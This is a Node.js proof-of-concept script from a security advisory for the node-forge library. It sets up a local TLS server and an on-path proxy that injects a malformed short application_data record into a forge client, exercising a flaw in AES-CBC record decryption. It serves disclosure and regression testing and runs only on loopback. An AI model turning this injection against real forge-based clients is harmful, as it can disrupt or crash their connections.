// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-mvv2-m5qf-cfcc
//
// Bhabani Sankar Das (@007bsd)
//
// Regression tests: tests/unit/tls.js ("AES-CBC record decryption").
//
// Run: node tests/pocs/ghsa-mvv2-m5qf-cfcc.js
// INJECT_LEN=16 runs the control; MAX_TLS=TLSv1 uses TLS 1.0. Uses
// loopback sockets on 127.0.0.1 and a Node.js TLS server.

'use strict';
const net = require('net'), tls = require('tls'), forge = require('../..');
const injectLen = +(process.env.INJECT_LEN || 0);
const maxVersion = process.env.MAX_TLS || 'TLSv1.1';

// self-signed server certificate
const keys = forge.pki.rsa.generateKeyPair(2048);
const crt = forge.pki.createCertificate();
crt.publicKey = keys.publicKey;
crt.serialNumber = '01';
crt.validity.notBefore = new Date(Date.now() - 864e5);
crt.validity.notAfter = new Date(Date.now() + 864e5);
crt.setSubject([{ name: 'commonName', value: 'server' }]);
crt.setIssuer([{ name: 'commonName', value: 'server' }]);
crt.sign(keys.privateKey, forge.md.sha256.create());
const cert = forge.pki.certificateToPem(crt), key = forge.pki.privateKeyToPem(keys.privateKey);

const server = tls.createServer({ cert, key, minVersion: 'TLSv1', maxVersion,
  ciphers: 'AES128-SHA:@SECLEVEL=0' }, s => {
  s.on('data', d => { console.log('[server] got: ' + d); inject(); });
  s.on('error', () => {});
});
let inject = () => {};
server.listen(0, '127.0.0.1', () => {
  const proxy = net.createServer(cs => {
    const ss = net.connect(server.address().port, '127.0.0.1');
    cs.pipe(ss); ss.pipe(cs);
    cs.on('error', () => {}); ss.on('error', () => {});
    inject = () => {
      const minor = maxVersion === 'TLSv1' ? 1 : 2;
      console.log('[on-path] injecting application_data record, TLS 1.' + (minor - 1) + ', length ' + injectLen);
      cs.write(Buffer.concat([Buffer.from([0x17, 3, minor, 0, injectLen]), Buffer.alloc(injectLen)]));
    };
  });
  proxy.listen(0, '127.0.0.1', () => {
    const sock = net.connect(proxy.address().port, '127.0.0.1');
    const c = forge.tls.createConnection({
      server: false, caStore: [cert],
      verify: (c, verified) => verified,
      connected: c => { console.log('[client] connected, TLS 1.' + (c.version.minor - 1)); c.prepare('hello'); },
      tlsDataReady: c => sock.write(Buffer.from(c.tlsData.getBytes(), 'binary')),
      dataReady: c => console.log('[client] got: ' + c.data.getBytes()),
      closed: () => {},
      error: (c, e) => console.log('[client] tls error: ' + e.message)
    });
    sock.on('connect', () => c.handshake());
    sock.on('data', d => c.process(d.toString('binary')));
    sock.on('error', () => {});
  });
});
setTimeout(() => { console.log('[poc] client process alive after 6s'); process.exit(0); }, 6000);
